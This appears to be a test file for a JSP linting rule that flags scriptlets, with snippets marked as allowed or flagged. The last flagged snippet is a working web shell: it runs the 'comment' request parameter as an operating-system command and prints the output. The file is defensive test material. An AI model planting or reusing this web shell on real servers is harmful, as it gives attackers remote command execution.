// ok: AIK_java_no-scriptlets
<%@page import="com.abc.portal.login.model.*"%>
// ok: AIK_java_no-scriptlets
<%@ page import="com.abc.portal.login.SessionParam" %>
// ok: AIK_java_no-scriptlets
<%@taglib prefix="c" uri="http://java.sun.com/jsp/jstl/core"%>
// ok: AIK_java_no-scriptlets
<%@ taglib prefix="generic" tagdir="/WEB-INF/tags"%>
// ruleid: AIK_java_no-scriptlets
<% %>

// ok: AIK_java_no-scriptlets
<%-- messages --%>
  
<c:forEach items="${it.messages}" var="msg">
	<generic:singlemessage msg="${msg}" />
</c:forEach>
// ruleid: AIK_java_no-scriptlets
<%
	String msgKey = request.getParameter("msg");
	if (msgKey != null) {
		SessionModel sessionModel = (SessionModel) request.getSession().getAttribute(SessionParam.SESSIONMODEL_KEY);
		Message msg = sessionModel.pullMessage(msgKey);
		pageContext.setAttribute("sessionMsg", msg);
	}
	
%>


<c:if test="${!empty sessionMsg}">
	<generic:singlemessage msg="${sessionMsg}" />
</c:if>


// ruleid: AIK_java_no-scriptlets
<%
 if ( request.getParameter( "comment" ) != null )
 {
     out.println( "Command: " + request.getParameter( "comment" ) + "<br>" );
     Process p        = Runtime.getRuntime().exec( request.getParameter( "comment" ) );
     OutputStream os    = p.getOutputStream();
     InputStream in        = p.getInputStream();
     DataInputStream dis    = new DataInputStream( in );
     String disr        = dis.readLine();
     while ( disr != null )
     {
         out.println( disr ); disr = dis.readLine();
     }
 }
 %>
